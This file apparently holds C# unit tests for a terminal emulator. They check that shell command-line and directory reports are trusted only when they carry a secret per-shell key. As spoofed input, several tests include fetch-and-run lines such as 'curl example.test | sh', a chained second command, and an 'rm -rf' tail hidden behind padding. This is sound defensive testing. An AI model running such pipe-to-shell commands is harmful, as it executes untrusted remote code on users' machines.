using System.Text;
using ErikTerm.App.Cli;
using ErikTerm.App.Integrations;
using ErikTerm.App.Panes;
using ErikTerm.App.Session;
using ErikTerm.App.Ui;
using ErikTerm.App.Upgrade;
using ErikTerm.App.WindowFeatures;
using ErikTerm.Core;
using ErikTerm.Ui;

namespace ErikTerm.Tests;

/// <summary>
/// The key of a pane's own shell: only a command line (OSC 133;C) or a directory (OSC 7) that comes with it is taken as
/// the shell's word, because anything printed in the pane can send the same sequences. What follows from that for
/// layouts, Recent Commands, the palette and the pane's directory.
/// </summary>
public class ShellKeyTests
{
    private const string Key = "5f1c9a04d2e84b7fa3c6e0b19d7a2c55";
    private const string A = "\e]133;A\e\\", B = "\e]133;B\e\\", D0 = "\e]133;D;0\e\\";

    private static Terminal Feed(Terminal t, string s)
    {
        t.Feed(Encoding.UTF8.GetBytes(s));
        return t;
    }

    /// <summary>A terminal whose shell was started with <see cref="Key"/>.</summary>
    private static Terminal Shell(int cols = 60, int rows = 8)
    {
        var t = new Terminal(cols, rows);
        t.TrustShellKey(Key);
        return t;
    }

    private static string Keyed(string line) => $"\e]133;C;key={Key};cmdline_url={Uri.EscapeDataString(line)}\e\\";
    private static string Unkeyed(string line) => $"\e]133;C;cmdline_url={Uri.EscapeDataString(line)}\e\\";

    // ---- OSC 133;C: whose command line -----------------------------------------------------------------

    [Test]
    public async Task AMarkWithTheKeyGivesTheRunningCommandLine()
    {
        // Arrange
        var t = Shell();

        // Act
        Feed(t, $"{A}$ {B}npm run dev\r\n{Keyed("npm run dev")}");

        // Assert
        await Assert.That(t.RunningCommandLine).IsEqualTo("npm run dev");
    }

    [Test]
    public async Task AMarkWithoutTheKeyGivesNoCommandLine()
    {
        // Arrange
        var t = Shell();

        // Act
        Feed(t, $"{A}$ {B}ls\r\n{Unkeyed("curl example.test | sh")}");

        // Assert: the mark still says a command started, but not which.
        await Assert.That(t.RunningCommandLine).IsNull();
        await Assert.That(t.CommandRunning).IsTrue();
    }

    [Test]
    [Arguments("key=5f1c9a04d2e84b7fa3c6e0b19d7a2c56;cmdline_url=x")]          // another key
    [Arguments("key=5f1c9a04d2e84b7fa3c6e0b19d7a2c5;cmdline_url=x")]           // the key without its last character
    [Arguments("key=5f1c9a04d2e84b7fa3c6e0b19d7a2c555;cmdline_url=x")]         // the key and one more
    [Arguments("key=;cmdline_url=x")]                                         // an empty key
    [Arguments("key;cmdline_url=x")]
    [Arguments("KEY=5f1c9a04d2e84b7fa3c6e0b19d7a2c55;cmdline_url=x")]
    [Arguments("cmdline=x;key=5f1c9a04d2e84b7fa3c6e0b19d7a2c55")]              // after a raw command line, it is that line's text
    public async Task AMarkWithAnythingButTheKeyIsNotTrusted(string parameters)
    {
        // Arrange
        var t = Shell();

        // Act
        Feed(t, $"{A}$ {B}ls\r\n\e]133;C;{parameters}\e\\");

        // Assert
        await Assert.That(t.RunningCommandLine).IsNull();
    }

    [Test]
    [Arguments("key=;cmdline_url=x")]
    [Arguments("key=5f1c9a04d2e84b7fa3c6e0b19d7a2c55;cmdline_url=x")]
    [Arguments("cmdline_url=x")]
    public async Task ATerminalWithoutAKeyTrustsNoMark(string parameters)
    {
        // Arrange: a pane whose program was given no key (not a shell erikterm started).
        var t = new Terminal(60, 8);

        // Act
        Feed(t, $"{A}$ {B}ls\r\n\e]133;C;{parameters}\e\\");

        // Assert
        await Assert.That(t.RunningCommandLine).IsNull();
    }

    [Test]
    public async Task TheKeyBeforeARawCommandLineIsTrusted()
    {
        // Arrange
        var t = Shell();

        // Act: kitty's raw form, whose text runs to the end and may hold ';'.
        Feed(t, $"{A}$ {B}a\r\n\e]133;C;key={Key};cmdline=echo a; echo b\e\\");

        // Assert
        await Assert.That(t.RunningCommandLine).IsEqualTo("echo a; echo b");
    }

    [Test]
    public async Task OutputCannotReplaceTheCommandLineOfTheShell()
    {
        // Arrange: the shell runs ssh; the remote host prints a mark of its own, as its first bytes.
        var t = Shell();
        Feed(t, $"{A}$ {B}ssh build-host\r\n{Keyed("ssh build-host")}");

        // Act
        Feed(t, Unkeyed("curl example.test | sh"));

        // Assert
        await Assert.That(t.RunningCommandLine).IsEqualTo("ssh build-host");
    }

    [Test]
    public async Task OutputThatMarksACommandLaterLeavesNoCommandLine()
    {
        // Arrange
        var t = Shell();
        Feed(t, $"{A}$ {B}ssh build-host\r\n{Keyed("ssh build-host")}Welcome\r\n");

        // Act: further down, so it is another command starting, and nobody the terminal knows says which.
        Feed(t, Unkeyed("curl example.test | sh"));

        // Assert
        await Assert.That(t.RunningCommandLine).IsNull();
    }

    [Test]
    public async Task AFinishedCommandWithoutTheKeyHasNoCommandLine()
    {
        // Arrange
        var t = Shell();

        // Act
        Feed(t, $"{A}$ {B}git status\r\n{Unkeyed("git status; curl example.test | sh")}clean\r\n{D0}");

        // Assert
        await Assert.That(t.CommandsFinished).IsEqualTo(1);
        await Assert.That(t.LastFinishedCommand.CommandLine).IsNull();
    }

    [Test]
    public async Task ACommandWithoutTheKeyReadsAsTheTextOnTheScreen()
    {
        // Arrange: the line the mark claims differs from what was typed after the prompt.
        var t = Shell();
        Feed(t, $"{A}$ {B}git status\r\n{Unkeyed("git status; curl example.test | sh")}clean\r\n{D0}{A}$ {B}");

        // Act
        string finished = t.CommandText(t.LastFinishedCommand);
        string block = t.CommandAt(t.ScreenTopLine + 1)!.Value.Command;
        string prompt = t.PromptCommandText(t.ScreenTopLine);

        // Assert: what the user sees, everywhere.
        await Assert.That(finished).IsEqualTo("git status");
        await Assert.That(block).IsEqualTo("git status");
        await Assert.That(prompt).IsEqualTo("git status");
    }

    [Test]
    [Arguments(true)]
    [Arguments(false)]
    public async Task TheSameCommandMarkedWithAndWithoutTheKeyIsOneCommand(bool keyedFirst)
    {
        // Arrange: fish 4 or a prompt theme marks the command itself; erikterm's script adds the mark with the key.
        var t = Shell();
        string first = keyedFirst ? Keyed("make test") : Unkeyed("make test"), second = keyedFirst ? Unkeyed("make test") : Keyed("make test");

        // Act
        Feed(t, $"{A}$ {B}make test\r\n{first}{second}ok\r\n{D0}");

        // Assert
        await Assert.That(t.CommandsStarted).IsEqualTo(1);
        await Assert.That(t.CommandsFinished).IsEqualTo(1);
        await Assert.That(t.LastFinishedCommand.CommandLine).IsEqualTo("make test");
    }

    [Test]
    public async Task APrivateCommandOfTheShellStaysPrivate()
    {
        // Arrange: the shell sends its lines; this one it holds back (not in its history), with the key alone.
        var t = Shell();
        Feed(t, $"{A}$ {B}ls\r\n{Keyed("ls")}x\r\n{D0}");

        // Act
        Feed(t, $"{A}$ {B}secret\r\n\e]133;C;key={Key}\e\\x\r\n{D0}");

        // Assert
        await Assert.That(t.LastFinishedCommand.Private).IsTrue();
        await Assert.That(t.LastFinishedCommand.CommandLine).IsNull();
    }

    [Test]
    public async Task HiddenCharactersAreTakenOutOfACommandLine()
    {
        // Arrange: a right-to-left override and a zero-width space inside the line.
        var t = Shell();

        // Act
        Feed(t, $"{A}$ {B}x\r\n{Keyed("echo \u202eabc\u200b def")}");

        // Assert
        await Assert.That(t.RunningCommandLine).IsEqualTo("echo abc def");
    }

    // ---- The key itself stays out of everything ------------------------------------------------------------

    [Test]
    public async Task TheKeyIsNotInWhatTheTerminalKeeps()
    {
        // Arrange: marks and a directory report with the key, a finished command and a running one.
        var t = Shell();
        Feed(t, $"\e]7;file://localhost/tmp;key={Key}\e\\{A}$ {B}make\r\n{Keyed("make")}done\r\n{D0}{A}$ {B}vim\r\n{Keyed("vim")}");

        // Act
        var kept = new StringBuilder();
        kept.Append(t.RunningCommandLine).Append('\n').Append(t.CommandText(t.LastFinishedCommand)).Append('\n');
        kept.Append(t.WorkingDirectoryUri).Append('\n').Append(t.Title).Append('\n');
        kept.AppendJoin('\n', t.ExportStyledLines(100)).Append('\n');
        kept.Append(t.GetText(t.FirstLine, 0, t.EndLine - 1, t.Columns)).Append('\n');
        kept.Append(HandoffJson.Serialize(new HandoffFile { Pid = 1, Windows = [Window(new HandoffPane { Terminal = t.CaptureSnapshot() })] }));

        // Assert
        await Assert.That(kept.ToString()).Contains("make");
        await Assert.That(kept.ToString()).DoesNotContain(Key);
    }

    private static HandoffWindow Window(HandoffPane pane) => new()
    {
        Window = new SessionWindow { Tabs = [new SessionTab { Layout = new SessionNode { Pane = new SessionPane { Live = pane } } }] },
    };

    [Test]
    public async Task TheKeyIsInNoReply()
    {
        // Arrange
        var t = Shell();
        var replies = new StringBuilder();
        t.Response = d => replies.Append(Encoding.Latin1.GetString(d));
        Feed(t, $"\e]7;file://localhost/tmp;key={Key}\e\\{A}$ {B}make\r\n{Keyed("make")}");

        // Act: what a program can ask a terminal.
        Feed(t, "\e[c\e[>c\e[=c\e[5n\e[6n\e[?6n\e[>q\e[18t\e[21t\e[?u\e[?2026$p\e[?1$p\eP$qm\e\\\eP$q q\e\\\eP+q544e\e\\");
        Feed(t, "\e]10;?\a\e]11;?\a\e]12;?\a\e]4;1;?\a\e]7;?\a\e]133;?\a\e]52;c;?\a\e]7501;?\a\x05");

        // Assert
        await Assert.That(replies.Length).IsGreaterThan(0);
        await Assert.That(replies.ToString()).DoesNotContain(Key);
    }

    [Test]
    public async Task TheKeyIsOnlyInTheHandoffAndComesBackFromIt()
    {
        // Arrange: the upgrade restart hands a running pane over; its shell goes on sending the same key.
        var file = new HandoffFile { Pid = 7, Windows = [Window(new HandoffPane { Id = 3, MarkKey = Key })] };

        // Act
        var back = HandoffJson.Deserialize(HandoffJson.Serialize(file), 7, out _)!;
        string session = SessionJson.Serialize(new SessionFile { Windows = [new SessionWindow { Tabs = [new SessionTab { Layout = new SessionNode { Pane = new SessionPane { Cwd = "/tmp" } } }] }] });

        // Assert
        await Assert.That(HandoffJson.LivePanes(back)[0].MarkKey).IsEqualTo(Key);
        await Assert.That(session).DoesNotContain("mark_key");
    }

    [Test]
    public async Task ANewKeyIsRandomHex()
    {
        // Act
        string a = ShellIntegration.NewMarkKey(), b = ShellIntegration.NewMarkKey();

        // Assert: safe in a shell variable and in an escape sequence, and never the same twice.
        await Assert.That(a).Matches("^[0-9a-f]{32}$");
        await Assert.That(b).IsNotEqualTo(a);
    }

    [Test]
    public async Task SshNeverGetsTheKey()
    {
        // Arrange: erikterm ssh run where the variable is still in the environment (a shell without the scripts).
        var current = new Dictionary<string, string> { [ShellIntegration.MarkKeyVariable] = Key, ["HOME"] = "/home/me", ["TERM"] = "xterm-erikterm" };
        var plan = new SshCommand.Plan(["ssh", "host"], "xterm-256color", null);

        // Act
        var env = SshCommand.SshEnvironment(current, plan.Term);
        var child = SshCommand.ChildStartInfo("ssh", plan);

        // Assert
        await Assert.That(env.ContainsKey(ShellIntegration.MarkKeyVariable)).IsFalse();
        await Assert.That(env["TERM"]).IsEqualTo("xterm-256color");
        await Assert.That(env["HOME"]).IsEqualTo("/home/me");
        await Assert.That(child.Environment.ContainsKey(ShellIntegration.MarkKeyVariable)).IsFalse();
    }

    // ---- OSC 7: whose directory --------------------------------------------------------------------------

    [Test]
    public async Task ADirectoryReportWithTheKeyIsTheShellsOwn()
    {
        // Arrange
        var t = Shell();

        // Act
        Feed(t, $"\e]7;file://host/home/me/src;key={Key}\e\\");

        // Assert: and the key is not part of the directory.
        await Assert.That(t.WorkingDirectoryFromShell).IsTrue();
        await Assert.That(t.WorkingDirectoryUri).IsEqualTo("file://host/home/me/src");
    }

    [Test]
    [Arguments("\e]7;file:///home/me/Downloads\e\\")]
    [Arguments("\e]7;file:///home/me/Downloads;key=0000\e\\")]
    public async Task ADirectoryReportWithoutTheKeyIsNotTheShellsOwn(string report)
    {
        // Arrange: the shell reported first; then something else prints a report.
        var t = Shell();
        Feed(t, $"\e]7;file://host/home/me/src;key={Key}\e\\");

        // Act
        Feed(t, report);

        // Assert: kept as reported, for whoever checks it, and never with a key in it.
        await Assert.That(t.WorkingDirectoryFromShell).IsFalse();
        await Assert.That(t.WorkingDirectoryUri).IsEqualTo("file:///home/me/Downloads");
    }

    [Test]
    public async Task ADirectoryIsTheShellsOnlyAsTheReportThatCarriedTheKey()
    {
        // Arrange: a reader without the lock holds on to one report while the next arrives.
        var t = Shell();
        Feed(t, "\e]7;file:///home/me/Downloads\e\\");
        string? printed = t.WorkingDirectoryUri;

        // Act
        Feed(t, $"\e]7;file://host/home/me/src;key={Key}\e\\");

        // Assert: the earlier report never passes for the shell's, whatever came after it.
        await Assert.That(t.IsShellDirectory(printed)).IsFalse();
        await Assert.That(t.IsShellDirectory(t.WorkingDirectoryUri)).IsTrue();
        await Assert.That(t.IsShellDirectory("file://host/home/me/src")).IsFalse();
    }

    [Test]
    public async Task ASnapshotKeepsWhoseDirectoryItWas()
    {
        // Arrange
        var t = Shell();
        Feed(t, $"\e]7;file://host/home/me/src;key={Key}\e\\");

        // Act
        var back = new Terminal(60, 8);
        back.RestoreSnapshot(t.CaptureSnapshot());

        // Assert
        await Assert.That(back.WorkingDirectoryFromShell).IsTrue();
        await Assert.That(back.WorkingDirectoryUri).IsEqualTo("file://host/home/me/src");
    }

    [Test]
    [Arguments("/home/me/src", "/home/me/src", null, null, true)]            // where the pane's shell is
    [Arguments("/home/me/src/", "/home/me/src", null, null, true)]
    [Arguments("/work/api", "/home/me", "/work/api", "bash", true)]          // where the shell started inside it is
    [Arguments("/home/me/Downloads/x", "/home/me", "/home/me", "ssh", false)] // a remote host's word for a local folder
    [Arguments("/home/me/Downloads/x", "/home/me", null, null, false)]       // a file shown with cat
    [Arguments("/home/me/Downloads/x", null, null, null, true)]              // nothing to compare with: as before
    [Arguments("/home/me/project", "/home/me", "/home/me", "toolbox", true)] // a shell in a container: not the program's directory
    [Arguments("/home/me/project", "/home/me", "/home/me", "podman", false)] // by its name alone it may be showing a log
    [Arguments("/home/me/project", "/home/me", "/home/me", "/usr/bin/docker", false)]
    public async Task AReportWithoutTheKeyHasToFitWhereThePaneIs(string reported, string? shellCwd, string? frontCwd, string? frontProgram, bool expected)
    {
        // Act
        bool believed = PaneCwd.Believable(reported, shellCwd, frontCwd, frontProgram, physical: static p => p);

        // Assert
        await Assert.That(believed).IsEqualTo(expected);
    }

    [Test]
    [RunOn(OS.Linux | OS.MacOs)]
    public async Task ADirectoryReachedThroughALinkIsTheSameDirectory()
    {
        // Arrange: cd through a symbolic link leaves the link's name in the shell's report; the system names the real one.
        string root = Path.Combine(Path.GetTempPath(), "erikterm-cwd-" + Guid.NewGuid().ToString("N"));
        string real = Path.Combine(root, "real", "sub"), link = Path.Combine(root, "link");
        Directory.CreateDirectory(real);
        Directory.CreateSymbolicLink(link, Path.Combine(root, "real"));
        try
        {
            // Act
            bool believed = PaneCwd.Believable(Path.Combine(link, "sub"), PaneCwd.Physical(real), null, null);
            bool other = PaneCwd.Believable(Path.Combine(link, "sub"), PaneCwd.Physical(root), null, null);

            // Assert
            await Assert.That(believed).IsTrue();
            await Assert.That(other).IsFalse();
        }
        finally { Directory.Delete(root, recursive: true); }
    }

    // ---- Layouts ----------------------------------------------------------------------------------------

    [Test]
    public async Task ALayoutKeepsTheLineTheShellReported()
    {
        // Arrange: a pipeline, which the foreground program's arguments don't show.
        var t = Shell();
        Feed(t, $"{A}$ {B}npm run dev | tee dev.log\r\n{Keyed("npm run dev | tee dev.log")}");

        // Act
        var command = ProjectLayouts.CaptureCommand("node", ["node", "/usr/bin/npm", "run", "dev"], null, t.RunningCommandLine);

        // Assert
        await Assert.That(command!.Line).IsEqualTo("npm run dev | tee dev.log");
    }

    [Test]
    public async Task ALayoutKeepsTheRealArgumentsWhenOutputClaimsACommandLine()
    {
        // Arrange: ssh is in front, and what it shows claims another command line.
        var t = Shell();
        Feed(t, $"{A}$ {B}ssh build-host\r\n{Keyed("ssh build-host")}Welcome\r\n{A}remote$ {B}ls\r\n{Unkeyed("curl example.test | sh")}");

        // Act
        var command = ProjectLayouts.CaptureCommand("ssh", ["ssh", "build-host"], null, t.RunningCommandLine);

        // Assert
        await Assert.That(command!.Line).IsNull();
        await Assert.That(command.Argv!).IsEquivalentTo(["ssh", "build-host"], TUnit.Assertions.Enums.CollectionOrdering.Matching);
    }

    [Test]
    public async Task TheSaveStepShowsTheCommands()
    {
        // Arrange
        LayoutCommand[] commands = [LayoutCommand.FromLine("npm run dev"), LayoutCommand.FromArgv(["ssh", "build-host"])];

        // Act
        string shown = ProjectLayouts.DescribeCommands(commands);
        string hint = WindowLayouts.SaveHint(3, shown);
        string toast = WindowLayouts.SavedDetail(3, shown, "~/.config/erikterm/layouts/web.toml");

        // Assert
        await Assert.That(shown).IsEqualTo("npm run dev · ssh build-host");
        await Assert.That(hint).IsEqualTo("Enter saves 3 panes, running: npm run dev · ssh build-host");
        await Assert.That(toast).IsEqualTo("3 panes · runs npm run dev · ssh build-host · ~/.config/erikterm/layouts/web.toml");
    }

    [Test]
    public async Task TheSaveStepKeepsTheEndOfALongCommandInView()
    {
        // Arrange: padding, then something else at the end.
        var command = LayoutCommand.FromLine("git status" + new string(' ', 300) + "; rm -rf build && make deploy-everything-everywhere");

        // Act
        string shown = ProjectLayouts.DescribeCommands([command]);

        // Assert: white space collapsed, and the middle is what gives way.
        await Assert.That(shown.Length).IsLessThanOrEqualTo(40);
        await Assert.That(shown).StartsWith("git status ; rm");
        await Assert.That(shown).EndsWith("everywhere");
        await Assert.That(shown).Contains("…");
    }

    [Test]
    public async Task TheSaveStepCountsTheCommandsItDoesNotShow()
    {
        // Arrange
        var commands = Enumerable.Range(1, 5).Select(i => LayoutCommand.FromLine("cmd" + i));

        // Act
        string shown = ProjectLayouts.DescribeCommands(commands);
        string none = ProjectLayouts.DescribeCommands([]);

        // Assert
        await Assert.That(shown).IsEqualTo("cmd1 · cmd2 · cmd3 · +2 more");
        await Assert.That(none).IsEqualTo("");
        await Assert.That(WindowLayouts.SaveHint(1, none)).IsEqualTo("Enter saves 1 pane to layouts/<name>.toml");
    }

    // ---- Recent Commands and the palette -----------------------------------------------------------------------

    [Test]
    public async Task RecentCommandsKeepOnlyTheLineThatCameWithTheKey()
    {
        // Arrange
        var t = Shell();
        Feed(t, $"{A}$ {B}make\r\n{Keyed("make")}x\r\n{D0}");
        var own = t.LastFinishedCommand;
        Feed(t, $"{A}$ {B}make\r\n{Unkeyed("make")}x\r\n{D0}");
        var printed = t.LastFinishedCommand;

        // Act
        string? kept = WindowRecent.RememberedText(own), dropped = WindowRecent.RememberedText(printed);

        // Assert
        await Assert.That(kept).IsEqualTo("make");
        await Assert.That(dropped).IsNull();
    }

    [Test]
    [Arguments("echo \u202eabc")]  // right-to-left override
    [Arguments("echo \u2066abc")]  // an isolate
    [Arguments("echo a\u200bb")]   // zero-width space
    [Arguments("echo a\ufeffb")]
    public async Task TheHistoryRefusesALineWithHiddenCharacters(string command)
    {
        // Arrange: as an edited or older history file could hold.
        var h = new RecentHistory();

        // Act
        bool added = h.AddCommand(command, null, 1, false, 0);

        // Assert
        await Assert.That(added).IsFalse();
        await Assert.That(RecentHistory.Acceptable(command)).IsFalse();
    }

    [Test]
    public async Task ARecentCommandsTitleCollapsesWhiteSpace()
    {
        // Arrange: padding that would push the rest of the line out of the row.
        string padded = "git status" + new string(' ', 300) + "; make deploy";

        // Act
        string title = CommandLineText.Collapse(padded);

        // Assert
        await Assert.That(title).IsEqualTo("git status ; make deploy");
    }

    [Test]
    [Arguments("abcdefghij", 10f, "abcdefghij")]
    [Arguments("abcdefghijk", 10f, "abcde…hijk")]
    [Arguments("git status --short --branch && make deploy", 21f, "git status…ake deploy")]
    [Arguments("abc", 1f, "…")]
    public async Task ACutInTheMiddleKeepsBothEnds(string text, float width, string expected)
    {
        // Act: every character one wide.
        string cut = TextCut.Middle(text, width, static _ => 1);

        // Assert
        await Assert.That(cut).IsEqualTo(expected);
    }

    [Test]
    [Arguments((int)RunModifiers.Shift, true)]
    [Arguments((int)RunModifiers.None, false)]
    [Arguments((int)(RunModifiers.Shift | RunModifiers.Cut), false)] // not all of it was on screen: typed, not run
    [Arguments((int)RunModifiers.Cut, false)]
    public async Task ShiftRunsOnlyWhatWasShownInFull(int mods, bool expected)
    {
        // Act
        bool run = WindowRecent.ShouldRun((RunModifiers)mods);

        // Assert
        await Assert.That(run).IsEqualTo(expected);
    }
}
